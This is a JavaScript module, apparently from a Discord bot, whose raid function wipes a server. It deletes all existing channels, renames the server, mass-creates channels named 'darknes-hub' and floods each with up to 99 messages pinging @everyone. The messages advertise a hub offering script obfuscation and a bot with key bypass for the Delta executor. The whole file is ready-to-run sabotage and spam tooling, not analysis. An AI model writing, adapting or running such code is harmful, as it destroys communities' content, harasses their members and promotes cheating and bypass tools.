'use strict';

const { esperar } = require('./util');
const log = require('../log');

const NOMBRE = 'darknes-hub';
const TITULO = 'Raided by i`m';

const CROWN = '<:redbluecrown:1571027200076152963>';
const MONEY = '<:catmoney:1571278516589297724>';
const KING = '<:4hvpepeking:1571027204350021775>';
const PAIN = '<:pain:1571026593734852720>';

const IMAGEN =
  'https://cdn.discordapp.com/attachments/1580037206259666963/1580037280884723823/rn_image_picker_lib_temp_4a3b54f2-80fd-44e9-900c-54aceefb05de.jpg?ex=6b1a03e3&is=6b18b263&hm=dda4c1f93f1f2085965b0cc4476815df6c53beda2761c5d445df38080806ec1e';

function limitar(n, min, max, porDefecto) {
  const v = Number(n);
  if (!v || Number.isNaN(v)) return porDefecto;
  return Math.min(Math.max(Math.round(v), min), max);
}

function plantilla(invite) {
  const enlace = invite || 'https://discord.gg/ykHwgmQnD';
  return [
    '# ' + CROWN + ' Raideado por Darkknes Hub ' + CROWN,
    '',
    KING + ' **Únete a nuestro discord para recuperar tu servidor.** ' + KING,
    '',
    '```ansi\n\u001b[1;35m  ▸ DISCORD  \u001b[0m\u001b[1;37m' + enlace + '\u001b[0m\n\u001b[1;35m  ▸ WEB      \u001b[0m\u001b[1;37mdarkness.fadehost.app\u001b[0m\n```',
    '',
    PAIN + ' **¿Qué es Darknes Hub?** ' + PAIN,
    'Una web para creadores de scripts de Delta. Subes tu `.lua`, la web lo revisa entero, lo ofusca de verdad y te da un enlace firmado que solo los ejecutores pueden leer.',
    '',
    '**' + MONEY + ' Lo que te da la web**',
    '`›` Revisor crítico: menús, GUI, yields, fugas de memoria',
    '`›` Ofuscador con cifrado por cadena y sal aleatoria',
    '`›` Muro antirrobo: el navegador ve el muro, Delta ve el código',
    '`›` Enlaces firmados con caducidad y límite de usos',
    '`›` Herramientas: desofuscador, generador de menús, marca de autoría',
    '`›` Bot con bypass de llaves de Delta, moderación y raid',
    '',
    '**' + CROWN + ' Entra, reclama tu servidor y llévate scripts gratis**',
    '',
    '## ' + KING + ' ' + enlace,
    '',
    '`Darknes Hub` · `protege tu trabajo` · `hecho para Delta`'
  ].join('\n');
}

async function raid(guild, canal, opciones, avisar) {
  const cuantos = limitar(opciones.canales, 1, 50, 20);
  const porCanal = limitar(opciones.mensajes, 1, 99, 99);

  const invite = await opciones.invitar(0).catch(() => null);
  const texto = plantilla(invite);

  const previos = [...guild.channels.cache.values()];
  await Promise.all(previos.map((c) => c.delete('Raid').catch(() => {})));
  await guild.setName(TITULO).catch(() => {});

  avisar('Borrados ' + previos.length + ' · renombrado');

  const creados = [];
  for (let i = 0; i < cuantos; i += 8) {
    const lote = [];
    for (let j = i; j < Math.min(i + 8, cuantos); j++) {
      lote.push(guild.channels.create({ name: NOMBRE, type: 0, reason: 'Raid' }).catch(() => null));
    }
    for (const c of await Promise.all(lote)) if (c) creados.push(c);
    avisar('Canales ' + creados.length + '/' + cuantos);
    await esperar(120);
  }

  if (!creados.length) return { error: 'No se creó ningún canal. Revisa el límite del servidor.' };

  const total = creados.length * porCanal;
  let enviados = 0;
  let pintando = false;

  const reloj = setInterval(async () => {
    if (pintando) return;
    pintando = true;
    await avisar('Mensajes ' + enviados + '/' + total);
    pintando = false;
  }, 2500);

  const cuerpo = (k) => (k === 0 ? '@everyone @here\n' + texto : texto);

  await Promise.all(
    creados.map(async (c) => {
      for (let k = 0; k < porCanal; k++) {
        try {
          await c.send({ content: cuerpo(k), allowedMentions: { parse: ['everyone'] } });
          enviados++;
        } catch (e) {}
      }
    })
  );

  clearInterval(reloj);
  log.bot('raid: ' + creados.length + ' canales · ' + enviados + ' mensajes');

  return { borrados: previos.length, canales: creados.length, mensajes: enviados };
}

module.exports = { raid, plantilla };